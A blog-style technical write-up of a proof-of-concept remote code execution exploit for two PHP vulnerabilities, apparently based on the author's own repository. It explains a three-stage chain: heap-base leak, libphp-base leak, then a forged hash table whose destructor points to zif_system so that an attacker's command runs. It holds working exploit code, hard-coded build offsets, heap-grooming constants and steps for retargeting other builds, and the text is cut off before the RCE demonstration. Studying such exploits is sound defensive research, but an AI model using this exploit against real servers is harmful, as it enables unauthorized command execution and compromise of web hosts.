---
title: php2shell - PoC and explanation
date: '2026-11-29T00:00:00+01:00'
url: http://localhost:4000/php2shell-PoC-and-explanation/
summary: Introduction
tags:
- php
- cve
---

# php2shell - PoC and explanation

# Introduction

A couple of weeks ago, when CVE-2026-109618 and CVE-2026-109619 were publicly released, I and many other unfortunate souls on this planet spent the following days locating and patching PHP on various machines. But one thing that was in the back of my mind the entire time was the question of just how "exploitable" these vulnerabilities are. Sure, they are both rated for severity 9.2 (critical) on the CVSS 4.0 score, but there was a lot of debate going around about how situational these exploits really are. So I decided to go down this rabbit hole, investigate the vulnerability, and try to put together some type of PoC to see just how critical this is.

## CVE-2026-109618 and CVE-2026-109619

Before we begin, I would like to briefly define what exactly these 2 CVEs are. NIST (and others) define them as an RCE (Remote Code Execution) and UAF (Use After Free) vulnerabilities in PHP, but let's be a little more specific and get into the actual primitives.

### CVE-2026-109618

This is an uninitialized-memory access primitive. An OOM-triggered longjmp() interrupts request initialization, leaving partially initialized request data. Subsequent cleanup reads or branches on that invalid state, enabling memory corruption and potentially RCE.

### CVE-2026-109619

And this is a use-after-free (UAF) primitive. PHP retains pointers to request-owned memory after it has been freed. A subsequent request handled by the same worker can reuse that memory, potentially allowing attacker-controlled data to occupy it and influence execution.

## Proof Of Concept (PoC)

A couple of days after the vulnerabilities were released to the public, some (mostly AI generated) exploits started popping up on GitHub, but in my testing, most were either very situational or simply did not work. After some searching, I stumbled upon [this repository](https://github.com/cozybear-dev/cve-2026-109618), which, while being quite restrictive (RCE limited to 14 bytes, exploit pinned to a specific PHP version, and the proof functionality seemingly broken among other things), I decided to fork the repo and do it myself. This entire writeup will be based on my own [cve-2026-109618](https://github.com/Urichh/cve-2026-109618) repository, but all credit for the initial exploit logic goes to a stranger on the internet going by [cozybear.dev](https://cozybear.dev/).

### The repository

The entire repo only contains a couple of files.

 - the attacker (`exploit.py`)
 - the target (Apache & PHP config)
 - `compose.yaml`, which sets up the environment

Let's first take a look at the target, as that is pretty straightforward. The actual website is incredibly basic as it just prints out "OK".

```php
<?php
echo "OK\n";
```

That's it. This is literally the entirety of `index.php`. This implies that the exploit does not depend on application logic and is instead abusing core PHP functionality.

Next up is the `apache.conf`, which is quite restrictive. This config was chosen to make exploitation easier, but it is not mandatory in most cases:

```
KeepAlive Off

<IfModule mpm_prefork_module>
    StartServers           1
    MinSpareServers        1
    MaxSpareServers        1
    MaxRequestWorkers      1
    ServerLimit            1
    MaxConnectionsPerChild 0
</IfModule>
```

One prefork worker, no keep-alive. The producer and the consumer are (almost) guaranteed to be handled by the same process (the replacement worker is forked from the pre-fork parent, so its address space layout is or at least should be deterministic). This is not mandatory, but it reduces the amount of brute-forcing required by the exploit to have the same workers handle specific requests.

Lastly, let's take a look at `php.ini`:

```
display_errors = On
display_startup_errors = On
error_reporting = E_ALL

memory_limit = 8M
post_max_size = 64M
upload_max_filesize = 64M
max_input_vars = 1000

session.save_path = "/tmp"
session.use_strict_mode = 0
session.use_cookies = 1
session.upload_progress.enabled = On
session.upload_progress.cleanup = On
```

The core relevant lines here are `memory_limit`, `session.upload_progress.enabled = On`, and `display_errors = On`.

the memory limit is intentionally set very low, so as to make the exploitation easier with smaller multipart requests. `8` is far below the default (usually 128M in most builds). The exploit should theoretically still work with larger memory limits, it would just take more tries to get predictable memory layout.

`session.upload_progress.enabled` is what enables multipart upload-progress functionality, which is needed for this exploit. Theoretically, we should not have to explicitly enable this, as it should be enabled by default on most builds.

`display_errors = On` allows the stale session data to be leaked over `Set-Cookie`. This is usually off in production configurations, but it varies heavily by deployment.

# The exploit

Here, we get to the main part of this writeup. The exploit itself is split into 3 logical stages, but before I get into that, I'd like to give some context.

## targeted build

This entire exploit is built around a very specific PHP build, which can be reproduced using the provided `compose.yaml` file. It works with PHP 8.4.26 (the latest unpatched version), specifically the Docker image `php@sha256:60111400ff77bdc44fa79b4f072afe49a42abba71e0846ad496be4761dc9c11a`. This is important because of the following constants used in the exploit:
 - ZIF_OFFSET = 0x465370
 - DTOR_OFFSET = 0x65EB60
 - HTDATA_OFFSET = 0x690D8

These are specific offsets from `libphp.so` base used in this exploit.

Alongside that, the script uses some hard-coded heap calibration fillers for the 3 stages of this exploit. These are, again, tied to this specific PHP build:

 - STAGE1_FILLERS = 841
 - STAGE2_FILLERS = 983
 - STAGE2_TARGET = 406
 - STAGE2_VALUE_LEN = 16
 - STAGE3_PADS = [(31, 31)] * 6

### Retrieving constants for other builds

If you wish to use a different PHP build with this exploit, you will need to locate the correct constants for that specific build. I will briefly show how to get the constants for this build, but the process is virtually the same for other builds.

First, you should pull and extract your desired docker image. For example: 

```bash
docker pull "php@sha256:60111400ff77bdc44fa79b4f072afe49a42abba71e0846ad496be4761dc9c11a"
docker create --name php-extract "php@sha256:60111400ff77bdc44fa79b4f072afe49a42abba71e0846ad496be4761dc9c11a"
docker export php-extract -o php-filesystem.tar
docker rm php-extract

mkdir -p php-files/
tar -xf php-filesystem.tar -C php-files/
```

This should provide you with the target `libphp.so` binary located at `./usr/lib/apache2/modules/libphp.so`. You can now extract the constants using a tool like [readelf](https://man7.org/linux/man-pages/man1/readelf.1.html):

```bash
readelf -Ws libphp.so | grep 'zif_system'
```

This should produce the following output:

```bash
urichh@toaster:~/php-files/usr/lib/apache2/modules$ readelf -Ws libphp.so | grep 'zif_system'
 16423: 0000000000465370    10 FUNC    LOCAL  DEFAULT   12 zif_system
urichh@toaster:~/php-files/usr/lib/apache2/modules$ 
```

Here, we can see the offset is `0x465370` like in `exploit.py`. Repeat this step for other desired symbols.

## Exploit setup

Before we get into the actual exploit logic, I would also like to first briefly explain the exploits `TARGET` class.

### Target class

The exploit creates a class called `TARGET`, which isn't strictly speaking necessary, but it makes exploitation easier. It mostly just defines some basic functions such as "_connect", "post", and "reader". Theoretically, the exploit could use a common library such as [Requests](https://pypi.org/project/requests/) for this, but that leaves us less control. One such reason is that during the multipart request OOM, the PHP worker sends back data while `post` is still running. We want to capture this data, which we are able to do with raw sockets, but if we were to use the "requests" library, we would not see output buffered out until the request finishes.

There are also a couple of other reasons, such as:

- starts reading before uploading
- tolerates connection resets and partial responses
- sends the body in controlled chunks
- captures Set-Cookie even if the worker dies
- supports the exact multipart bytes and headers the heap layout expects

### Multipart requests

I've used the term "multipart" request a few times already, and I will surely use plenty more times in the future, so I want to briefly explain what exactly a multipart request even is.

A multipart request is a single HTTP request body containing several smaller mini-requests, called parts. It's primarily designed for HTML forms that submit both text fields and files. These parts are separated from each other with "boundaries". Below is an example multipart request:

```
POST /upload.php HTTP/1.1
Content-Type: multipart/form-data; boundary=XYZ
Content-Length: ... 

--XYZ
Content-Disposition: form-data; name="username"

alice
--XYZ
Content-Disposition: form-data; name="file"; filename="hello.txt"
Content-Type: text/plain

Hello!
--XYZ--
```

### How does OOM occur in multipart request handling?

Multipart requests are parsed by PHP in parts. These parts are written into memory, and if a part (later) exceeds the memory limit, the upload multipart upload is aborted. This leads to the **OOM bailout** (also called emergency exit).

The reason we use multipart requests is that it is generally hard to exhaust the worker's memory due to things such as `post_max_size` and `max_file_uploads`. However, i've seen some people online ([specifically this guy](https://www.youtube.com/watch?v=K8EXJIDk-K4&t=134s) claim that with multipart uploads, manually setting the file name to blank ("") makes the `max_file_uploads` limit not apply, but in my testing (and this exploit as well), that is not necesarry to reach the memory limit, as any file name will do.

## Exploit stages

From a high-level overview, this exploit is split into 3 stages:

1. leak zend heap base
2. leak libphp base
3. forge objects into RCE

The first two stages are necessary due to [ASLR](https://en.wikipedia.org/wiki/Address_space_layout_randomization), as we need to leak the addresses for each new run.

### GDB setup

I'm adding this section later, but I forgot to mention that this exploit will launch GDB in the target container for easier debugging. The GDB instance is exposed on port 1234, so you can connect to it by running GDB (I personally use [pwndbg](https://github.com/pwndbg/pwndbg)) and run `target remote 127.0.0.1:1234`. By default, GDB will hit breakpoints in each stage of the exploit, but you can toggle that. If you would like to run the exploit without any debugging, you can run the attacker script with the `--no-gdb` flag, and it will ignore all GDB-related code. Now let's get back to the writeup.

# Stage 1:

As explained above, the main purpose of stage 1 of the exploit is to leak the [Zend MM](https://wiki.php.net/internals/zend_mm) heap base. We want this because the exploit will eventually have to create fake PHP objects at known addresses, and those addresses will change due to ASLR. Therefore, leaking the heap base lets us work with "static" offsets from that base.

The exploit often sends two requests, called the "producer" and the "consumer", which create the corrupted state and write to the freed memory respectively (UAF). I will now briefly explain the two, as this will come up again in this writeup.

### Producer

The producer, also sometimes referred to as "request A" in this writeup, sends a multipart upload containing the `session-upload-progress` fields and a large payload. With PHP's 8 MB memory limit, session initialization hits an Out of Memory (OOM) bailout before cleanup completes. PHP then retains a [dangling pointer](https://en.wikipedia.org/wiki/Dangling_pointer) (`PS(http_session_vars)`) to request owned session memory even though that memory is freed when the request ends, creating the dangling state the exploit needs. This request is quite generic across its uses in the exploit.

### Consumer

The consumer, also sometimes referred to as "request B" in this writeup, is then handled by the same worker as the producer. It sends many carefully sized fields (we'll get to that later) so that PHP's allocator reuses the memory freed by the producer. Attacker controlled data is then placed where the stale session object used to be, including a forged string with an artificially large length. When PHP later processes that stale session data, it reads beyond the intended allocation and leaks heap pointers through the `Set-Cookie` response. Unlike the producer, the consumer is implemented separately in each stage of the exploit, as it differs based on our desired data.


## Setting up UAF

In this stage, the `producer` request looks like this:

```python
self._producer(
    [{"name": f"p{i:04d}", "data": b"x"} for i in range(1001)],
    b"S" * 17,
    timeout=120
)
```
This is just a bunch of filler data to reach the desired length. Afterwards, it appends a few important multipart fields:

 - PHPSESSID
 - PHP_SESSION_UPLOAD_PROGRESS
 - a file field (as a workaround for max post limits and such)
 - a "big" field, in this case 12MB, to consume our workers max memory of 8MB

The `PHP_SESSION_UPLOAD_PROGRESS` field here causes PHP's upload-progress mechanism to initialize a session while parsing the multipart request, which we obviously want, because that leaves the dangling pointer later.

So in a very brief overview, what we've done here is: PHP begins parsing the multipart request -> upload-progress initializes session data -> the big `big` field consumes the worker's memory -> PHP performs an OOM bailout during session initialization, which, due to PHP's improper cleanup procedures, leaves the pointer dangling. This leads us to a Use-After-Free (UAF), which will be abused later. The next request is then handled by the same Apache worker (in this case, it is guaranteed due to the one-worker limit in the Apache config).

Then, the `consumer` sends 841 filler words (determined by manual heap grooming, constant would have to be changed for a different build), which just makes later allocations land at the location previously occupied by the stale session-related object. This is (one of the parts) which is quite "finnicky", as a lot of the exploit depends on specific heap structures which differ from build to build.

The consumer then sends a forged 79-byte string:

```python
forge = bytearray(b"A" * 79)
struct.pack_into("<Q", forge, 0x10, 0x1000)
forge[0x18] = ord("L")
parts.append({"name": "1999", "data": bytes(forge)})
```

This is a specific string: in the Zend engine (in our case specifically 64bit), a `zend_string` generally has this layout, which I pulled straight from the [Zend source code](https://github.com/php/php-src/blob/master/Zend/zend_string.h):

```C
struct _zend_string {
    zend_refcounted_h gc;
    zend_ulong        h;
    size_t            len;
    char              val[1];
};
```

If we "translate" the zend_string into memory addresses, the layout looks approximately like this:

```
0x00  reference information
0x08  precomputed hash
0x10  length (!!!)
0x18  beginning of the text
```

And then we can look at the sent request:

```python
forge = bytearray(b"A" * 79)
struct.pack_into("<Q", forge, 0x10, 0x1000)
forge[0x18] = ord("L")
```

In this case, only offsets `0x10` and `0x18` really matter:

 - `0x10` is manually set to `0x1000`, so PHP thinks the string is 4096 bytes long (instead of the actual 79)
 - `0x18` is changed from 'A' to 'L', making the first bytes look like a session string beginning with `L`.

The fake string length will come into play a little later, as this will make PHP dump heap contents far beyond only the expected string, which we need to leak the heap base (remember, that's still the entire purpose of stage 1).

After the multipart request is sent, the stale session state causes PHP to process the forged object as if it were the old session identifier. Later, PHP URL-encodes that session data while generating the `Set-Cookie` header. Because the forged string claims to be 4096 bytes long, PHP reads beyond the intended 79-byte allocation. The bytes after the string include heap metadata and pointers.

Those bytes are then returned in the HTTP response through the `PHPSESSID` cookie. The exploit deliberately starts reading the response before finishing the upload because the worker may abort immediately after emitting the cookie. This is one of the main reasons this exploit goes through the pain of creating the custom "Target" class.

## Interpreting the response

Now, let's take a look at (part of) the response we get back:

```bash
urichh@toaster:~/Desktop/cve-2026-109618$ python3 attacker/exploit.py --cmd 'pwd>/proof.txt' --retries 5 -u http://127.0.0.1:8098/index.php
[*] target http://127.0.0.1:8098/index.php cmd='pwd>/proof.txt'
[*] offsets zif=0x465370 dtor=0x65eb60 htdata=0x690d8
[*] rotating worker
[*] stage 1: heap leak (1/5)
Attached; pid = 155
Listening on port 1234
[*] gdbserver listening on 127.0.0.1:1234
[*] In local GDB, run:
    target remote 127.0.0.1:1234
[*] Press Enter after setting breakpoints and continuing... 
Remote debugging from host ::ffff:172.19.0.1, port 55292

[*] leaked PHPSESSID bytes: 4096
[*] pointer values found: 100
    offset 0x38: 0x00007f826f0a70a0
    offset 0x68: 0x00007f826f0a70c0
    offset 0x88: 0x00007f826f0a70f0
    offset 0xa8: 0x00007f826f0a7100
    offset 0xd8: 0x00007f826f0a7140
    offset 0xe8: 0x00007f826f0a7140
    offset 0x128: 0x00007f826f0a7190
    offset 0x168: 0x00007f826f0a71c0
    offset 0x178: 0x00007f826f0a71e0
    offset 0x1a8: 0x00007f826f0a7200
    offset 0x1c8: 0x00007f826f0a7230
    offset 0x1e8: 0x00007f826f0a7240
    offset 0x218: 0x00007f826f0a7280
    offset 0x228: 0x00007f826f0a7280
    offset 0x268: 0x00007f826f0a72d0
    offset 0x2a8: 0x00007f826f0a7300
    offset 0x2b8: 0x00007f826f0a732b
    offset 0x2e8: 0x00007f826f0a7340
    offset 0x308: 0x00007f826f0a7370
    offset 0x328: 0x00007f826f0a7380
    offset 0x358: 0x00007f826f0a73c0
    offset 0x368: 0x00007f826f0a73c0
    offset 0x3a8: 0x00007f826f0a7410
    offset 0x3e8: 0x00007f826f0a7440
    offset 0x3f8: 0x00007f826f0a7460
    offset 0x428: 0x00007f826f0a7480
    offset 0x448: 0x00007f826f0a74b0
    offset 0x468: 0x00007f826f0a74c0
    offset 0x498: 0x00007f826f0a7500
    offset 0x4a8: 0x00007f826f0a7500
    offset 0x4e8: 0x00007f826f0a7550
    offset 0x528: 0x00007f826f0a7580
    ... 68 more
[+] Zend MM chunk base: 0x7f826f000000
[+] Zend MM chunk base = 0x7f826f000000
[*] rotating worker
```

As you can see, PHP returns a bunch of data in the `Set-Cookie` cookie, but we only really care about the data that looks like memory addresses, which we print to the terminal. At this point, realistically, the exploit just "guesses" what the base is. We know that the heap probably starts at a 2 MB boundary, so the exploit aligns each leaked pointer down to a 2 MB boundary (clears the bottom 21 bits): `address & ~0x1FFFFF`.

For example:

```
leaked pointer: 0x00007f826f0a70a0
mask:           0xffffffffffe00000
result:         0x00007f826f000000
```

The exploit performs this for all 100 detected pointers, counts which aligned base appears most often, and accepts it if it appears at least eight times.

So 0x7f826f000000 is the dominant 2 MB-aligned Zend MM chunk base and not directly the pointer value. This entire approach is honestly a little scuffed, but it works surprisingly well. Overall, that's it! In most cases, this reliably returns the valid heap base.

### A fun GDB intermission

Before we go into stage 2 of the exploit, I'd like to take a moment and look at stage 1 when in memory.

Normally, part 1 writes 12MBs of 'B's into memory (big). You can view with gdb by first getting the address (leaked in cookie), and then finding in memory: `find 0x00007f826f000000, 0x00007f8270000000, 0x4242424242424242`. Note that the values here are obviously placeholders. Replace with leaked values. We can also see all the X's (stage 1 filler):

```bash
pwndbg> x/256xg 0x00007f80bcea6f00
0x7f80bcea6f00: 0x0000001600000001      0x0000000000000000
0x7f80bcea6f10: 0x0000000000000030      0x7878783933383076
0x7f80bcea6f20: 0x7878787878787878      0x7878787878787878
0x7f80bcea6f30: 0x7878787878787878      0x7878787878787878
0x7f80bcea6f40: 0x7878787878787878      0x1c52c09b8505e900
0x7f80bcea6f50: 0x00007f80bcea6eb0      0x0000000000000000
0x7f80bcea6f60: 0x0000000000000030      0x7878783034383076
0x7f80bcea6f70: 0x7878787878787878      0x7878787878787878
0x7f80bcea6f80: 0x7878787878787878      0x7878787878787878
0x7f80bcea6f90: 0x7878787878787878      0xfc53c09b8505e977
0x7f80bcea6fa0: 0x0000001600000001      0x0000000000000000
0x7f80bcea6fb0: 0x0000000000000030      0x7878783034383076
0x7f80bcea6fc0: 0x7878787878787878      0x7878787878787878
0x7f80bcea6fd0: 0x7878787878787878      0x7878787878787878
0x7f80bcea6fe0: 0x7878787878787878      0x0000000000000000
0x7f80bcea6ff0: 0x0000000000000000      0x0000000000000000
0x7f80bcea7000: 0x00007f80bcea704f      0x0000000000000000
0x7f80bcea7010: 0x000000000000002f      0x742064656c696146
0x7f80bcea7020: 0x732064616572206f      0x64206e6f69737365
0x7f80bcea7030: 0x6c6966203a617461      0x6874617028207365
0x7f80bcea7040: 0x0029706d742f203a      0x1c4dc09b8505e977
0x7f80bcea7050: 0x00007f80bcea70a0      0x0000000000000000
0x7f80bcea7060: 0x0000000000000000      0x0000000000000000
0x7f80bcea7070: 0x0000000000000000      0x47f8f04d3f7f6f39
0x7f80bcea7080: 0x00007f80bcea70c0      0x0000000000000000
0x7f80bcea7090: 0x0000000000000000      0xec4dc09b8505e977
0x7f80bcea70a0: 0x00007f80bcea70f0      0x0000000000000000
0x7f80bcea70b0: 0x0000000000000000      0x07f8f04d3f7f6f39
0x7f80bcea70c0: 0x00007f80bcea7100      0x0000000000000000
0x7f80bcea70d0: 0x0000000000000000      0x0000000000000000
0x7f80bcea70e0: 0x0000000000000000      0xbc4dc09b8505e977
...
pwndbg>
```

and then this part around `0x7f80bcea7000`:

```bash
0x7f80bcea7000: 0x00007f80bcea704f      0x0000000000000000
0x7f80bcea7010: 0x000000000000002f      0x742064656c696146
0x7f80bcea7020: 0x732064616572206f      0x64206e6f69737365
0x7f80bcea7030: 0x6c6966203a617461      0x6874617028207365
0x7f80bcea7040: 0x0029706d742f203a      0x1c4dc09b8505e977
0x7f80bcea7050: 0x00007f80bcea70a0      0x0000000000000000
```

is actually decoded string:

```bash
pwndbg> x/32s 0x7f80bcea7000
0x7f80bcea7000: "Op꼀\177"
0x7f80bcea7007: ""
0x7f80bcea7008: ""
0x7f80bcea7009: ""
0x7f80bcea700a: ""
0x7f80bcea700b: ""
0x7f80bcea700c: ""
0x7f80bcea700d: ""
0x7f80bcea700e: ""
0x7f80bcea700f: ""
0x7f80bcea7010: "/"
0x7f80bcea7012: ""
0x7f80bcea7013: ""
0x7f80bcea7014: ""
0x7f80bcea7015: ""
0x7f80bcea7016: ""
0x7f80bcea7017: ""
0x7f80bcea7018: "Failed to read session data: files (path: /tmp)"
0x7f80bcea7048: "w\351\005\205\233\300M\034\240p꼀\177"
0x7f80bcea7057: ""
0x7f80bcea7058: ""
...
pwndbg>
```

# Stage 2

In stage 2 of the exploit, our end goal is to leak the `libphp` base. After stage 1 leaks the Zend heap address, stage 2 performs the same basic setup again, but instead of finding heap pointers, it arranges memory so the cookie reveals the address of a PHP library function.

Again, a producer request is sent to create a stale session state, but I'm not going to go into that again.

Afterward, the exploit sends a consumer request that sends 998 multipart values (again, this is specific to the build):

```python
for i in range(STAGE2_FILLERS):
    n = STAGE2_VALUE_LEN if i == STAGE2_TARGET else 1
    for j in range(n):
        parts.append({
            "name": f"a{i:04d}[{j}]",
            "data": (b"z" if i == STAGE2_TARGET else b"x") * STAGE2_VALUE_LEN
        })
```

As you can see in the loop, most entries are 16byte fields. However, at allocation 406 (a constant for this build), PHP creates 16 fields, each containing 16 z's.

I specifically changed the exploit to place z's at the pre-defined offset so that it's easier to find in a debugger, which helps with heap grooming to get the precise offset for the build. For example, if we set a debugger breakpoint after the second post request, we can then go looking for the specific area in memory containing z bytes (8 z bytes are 0x7a7a7a7a7a7a7a7a in hex - as per ASCII):

```bash
pwndbg> find 0x7f848d200000, 0x7f848d300000, 0x7a7a7a7a7a7a7a7a
0x7f848d2b29a8
0x7f848d2b29a9
0x7f848d2b29aa
0x7f848d2b29ab
0x7f848d2b29ac
0x7f848d2b29ad
0x7f848d2b29ae
0x7f848d2b29af
0x7f848d2b29b0
0x7f848d2b29d8
0x7f848d2b29d9
0x7f848d2b29da
0x7f848d2b29db
0x7f848d2b29dc
0x7f848d2b29dd
0x7f848d2b29de
0x7f848d2b29df
0x7f848d2b29e0
0x7f848d2b2a08
0x7f848d2b2a09
0x7f848d2b2a0a
...
288 patterns found.
```
Then if we look a little before that in memory, we can see where the z's start:

```bash
pwndbg> x/32xg 0x7f848d2b2928
0x7f848d2b2928: 0x8a7044baf9e11200      0x00007f848d2b28d0
0x7f848d2b2938: 0x0000000000000000      0x0000000000000010
0x7f848d2b2948: 0x7878787878787878      0x7878787878787878
0x7f848d2b2958: 0x6a7144baf9e1125e      0x0000001600000001
0x7f848d2b2968: 0x0000000000000000      0x0000000000000010
0x7f848d2b2978: 0x7878787878787878      0x7878787878787878 <-- x bytes
0x7f848d2b2988: 0x2a7044baf9e11200      0x00007f848d2b2930
0x7f848d2b2998: 0x0000000000000000      0x0000000000000010
0x7f848d2b29a8: 0x7a7a7a7a7a7a7a7a      0x7a7a7a7a7a7a7a7a <-- beginning of z bytes
0x7f848d2b29b8: 0x8a7044baf9e1125e      0x0000001600000001
0x7f848d2b29c8: 0x0000000000000000      0x0000000000000010
0x7f848d2b29d8: 0x7a7a7a7a7a7a7a7a      0x7a7a7a7a7a7a7a7a
0x7f848d2b29e8: 0x4a7044baf9e11200      0x00007f848d2b2990
0x7f848d2b29f8: 0x0000000000000000      0x0000000000000010
0x7f848d2b2a08: 0x7a7a7a7a7a7a7a7a      0x7a7a7a7a7a7a7a7a
0x7f848d2b2a18: 0x2a7044baf9e1125e      0x0000001600000001
pwndbg> 
```

You can see in this printout precisely where the fillers (noted as x bytes) end and where the z's begin. Since this isn't a pure C-style string but instead Zend/PHP objects, they are spaced 0x30 bytes apart because PHP stores each 16-byte value inside a Zend string allocation with metadata:

```bash
0x...29a8: zzzzzzzzzzzzzzzz
0x...29b8: allocator/Zend metadata
0x...29d8: zzzzzzzzzzzzzzzz
```

The bytes before and after the Z's are Zend string metadata and allocator padding. Specifically, the 'z' region begins at each string's `val` field after the 24byte header. The other values are stuff like gc/reference information, hash state, lenght fields etc. I'm really not sure and can't be bothered to research it further.

The consumer also sets the following parts in the multipart request:

```python
parts = [
    {"name": "PHPSESSID", "data": SID},
    {"name": "PHP_SESSION_UPLOAD_PROGRESS", "data": b"pwn"},
]
```

These fields make the new request enter the same upload-progress/session code path:
- PHPSESSID supplies the session ID PHP should use (same as before)
- PHP_SESSION_UPLOAD_PROGRESS is PHP's special upload-progress field name whose presence activates the session upload-progress callback while PHP parses the multipart upload.

Together, they make PHP initialize/use session upload-progress state during request parsing, before index.php runs. b"pwn" is just an arbitrary progress value here.

## How this leaks libphp base

During the OOM bailout, we get a cookie with leaked heap values again, just like in part 1 of the exploit, so I'm not going to get into that again. Where the logic differs here is how the libphp base is retrieved from the cookie values.

The `libphp_base_from_cookie()` function assumes the cookie begins with a leaked 16-byte structure. It extracts the pointer beginning at cookie offset 8 (`ptr = int.from_bytes(raw[8:16], "little")`). The specific identifiers we're looking for are `nNextFreeElement` and `pDestructor` (PHP's object destructor function), which will come into play in stage 3 (we'll get to that later). However, the specific offset we are looking for (the one with a known static offset from base) is `zval_ptr_dtor`. This is one of the values we manually looked up earlier in the writeup (see the sub-chapter "Retrieving constants for other builds"). `zval_ptr_dtor` is just [PHP's internal cleanup function](https://www.phpinternalsbook.com/php5/zvals/memory_management.html), which decrements the object's reference count and destroys the value when no references remain (a fairly standard object "retirement").

The well-know, previously discovered offset for `zval_ptr_dtor` is: `DTOR_OFFSET = 0x65EB60`. The parsing function then does some basic validation to check that the pointer resembles a real user-space address and that the pointer's low 12 bits match the known symbol offset:

```python
if (ptr & 0xFFF) != (dtor_offset & 0xFFF):
    return 0
```

Therefore, ta-daa, we can get the libphp base by simply subtracting the `DTOR_OFFSET` from the leaked pointer, which gives us our desired `libphp.so` base :D.


# Stage 3

Here we get to the fun part :). The end goal of stage 3 is to achieve RCE by calling PHPs `system()` (or rather `zif_system()`) function, which will allow us to execute arbitrary commands. The way we do this is by referencing PHPs `zif_system()` instead of the expected `pDestructor()` function when the object gets destroyed, which let's us execute arbitrary code.

Just like in the first 2 stages of this exploit, we create and send a consumer and producer request to once again produce a fresh dangling pointer to `PS(http_session_vars)` (I'm not going to get into this again).

Then, we create the payload for the consumer request. The payload is defined separately in its own function `_payload(self, htdata: int, zif: int)`, which takes the two offsets discovered in stages 1 and 2 as arguments. It also uses the user specified `cmd` string, which is the command we wish to execute on the vulnerable system (we'll get to that later). Due to heap grooming, the command is currently limited to 14 bytes, but I could extend that in the future, it would just require some effort to do some manual heap grooming again. For now, just to demonstrate RCE, 14 bytes should be enough.

## The payload

Because this part of the exploit is especially sensitive to precise placements and offsets, the exploit manually crafts the request byte-by-byte. I'm not going to show the entire payload (you can view it yourself in the source code), but I can give a quick sneak peek:

```python
def _payload(self, htdata: int, zif: int) -> tuple[bytes, bytes]:
    cmd = self.cmd
    ht = bytearray(167)

    # zend_array interpreted as the reference's array value
    struct.pack_into("<II", ht, 0x00, 1, 7)                  # gc: rc=1, IS_ARRAY
    struct.pack_into("<II", ht, 0x08, 0x10, 0xFFFFFFF8)      # flags, nTableMask
    struct.pack_into("<Q", ht, 0x10, htdata + 0x20)          # arData
    struct.pack_into("<II", ht, 0x18, 1, 1)                  # nNumUsed, nNumOfElements
    struct.pack_into("<II", ht, 0x20, 8, 0)                  # nTableSize, nInternalPointer
    struct.pack_into("<Q", ht, 0x28, 0)                      # nNextFreeElement
    struct.pack_into("<Q", ht, 0x30, zif)                    # pDestructor = zif_system
    ...
```

The payload function returns a byte buffer called `ht`, which is the forged PHP array/hash table. Its metadata includes a destructor callback (labeled `pDestructor`) and sets it to the previously (stage 2) recovered address of `zif_system` (or rather just `zif` here).

This should go without saying, but this code does not construct a PHP array through PHP's normal API. Instead, it writes bytes into `ht`, which are then interpreted as if they were a Zend array header when the vulnerable cleanup code reads the memory.

Also, another quick intermission: the `<II`, `<Q`, and similar symbols you can see inside the `struct.pack_into()` lines specify the data types. For example, `<I` is a 32bit unsigned integer and `<Q` is a 64-bit unsigned integer. This is done to stick to the exact layout Zend expects of its objects. The approximate HashTable struct is [defined as follows](https://www.phpinternalsbook.com/php5/hashtables/basic_structure.html):
```C
typedef struct _hashtable {
    uint nTableSize;
    uint nTableMask;
    uint nNumOfElements;
    ulong nNextFreeElement;
    Bucket *pInternalPointer;
    Bucket *pListHead;
    Bucket *pListTail;
    Bucket **arBuckets;
    dtor_func_t pDestructor;
    zend_bool persistent;
    unsigned char nApplyCount;
    zend_bool bApplyProtection;
#if ZEND_DEBUG
    int inconsistent;
#endif
} HashTable;
```

More sources are available [here](https://github.com/php/php-src/blob/PHP-8.4/Zend/zend_hash.h) and [here](https://github.com/php/php-src/blob/PHP-8.4/Zend/zend_types.h). Please also keep in mind that the structure may change by PHP version.

In this case we ignore the `Bucket` lines and let's just focus on whats important: the `pDestructor = zif_system`. The hex values (such as the `0x30` before `zif`) just tell us at which offset inside the byte array to write the specified data (notice it's all sequential).

Once we've got the forged Zend array set up, we also need to make a forged Zend execution frame (`zend_execute_data`), which is needed for the function call (`pDestructor`). The execution frame tracks the current call's state and instructions showing Zend where to find its arguments (relevant later for supplying our input). The code manually sets `e = 0x20` (after the bucket zval area) and then writes all values at offsets relative to that:

```python
    # Forged zend_execute_data at the bucket's zval address (htdata+0x20).
    # zif_system() reads one string argument from here.
    e = 0x20
    struct.pack_into("<Q", ht, e + 0x00, 0)                  # opline
    struct.pack_into("<Q", ht, e + 0x08, 0)                  # call
    struct.pack_into("<Q", ht, e + 0x10, zif)                # return_value
    struct.pack_into("<Q", ht, e + 0x18, 0)                  # func
    struct.pack_into("<Q", ht, e + 0x20, 0)                  # This.value
    struct.pack_into("<I", ht, e + 0x28, 0)                  # This.type_info
    struct.pack_into("<I", ht, e + 0x2C, 1)                  # num_args = 1
    struct.pack_into("<Q", ht, e + 0x30, 0)                  # prev_execute_data
    struct.pack_into("<Q", ht, e + 0x38, 0)                  # symbol_table
    struct.pack_into("<I", ht, e + 0x40, 0)                  # call_info
    struct.pack_into("<Q", ht, e + 0x50, htdata + 0x80)      # arg 1 value
    struct.pack_into("<I", ht, e + 0x58, 6)                  # arg 1: IS_STRING
```

This satisfies the expected PHP 8.4 `zend_execute_data` structure, which can be found [here - lines 615 through 625](https://github.com/php/php-src/blob/PHP-8.4/Zend/zend_compile.h):

```c
struct _zend_execute_data {
	const zend_op       *opline;           /* executed opline                */
	zend_execute_data   *call;             /* current call                   */
	zval                *return_value;     /* THIS POINTER GETS SWAPPED OUT  */
	zend_function       *func;             /* executed function              */
	zval                 This;             /* this + call_info + num_args    */
	zend_execute_data   *prev_execute_data;
	zend_array          *symbol_table;
	void               **run_time_cache;   /* cache op_array->run_time_cache */
	zend_array          *extra_named_params;
};
```

And for the last part of the payload, we have the following:

```python
    # Forged zend_string holding the command.
    struct.pack_into("<II", ht, 0x80, 1, 0x106)              # gc: rc=1, IS_STRING
    struct.pack_into("<Q", ht, 0x88, 0)                      # h
    struct.pack_into("<Q", ht, 0x90, len(cmd))               # len
    ht[0x98:0x98 + len(cmd)] = cmd
    ht[0x98 + len(cmd)] = 0
```

This just creates a Zend string inside the `ht` byte buffer that contains our attacker supplied command, which is then referenced during `zend_execute_data` (explained before).

And this is pretty much it! Stage 3 of the exploit lastly sends the final multipart "consumer" request with the payload byte buffer in the "part/data" fields. When object creation fails due to OOM, and PHP attempts to destroy the object, it essentially calls `system(cmd)` instead of the object destructor, which lets us execute arbitrary code on the target.

## Proof of RCE (and how to reproduce)

Let's briefly show the RCE in action. In order to do this, we will simply run the `id` command, which identifies the user, and save the output into a file called `proof.txt` in the containers root directory.

First, let's start the container and check the root directory:

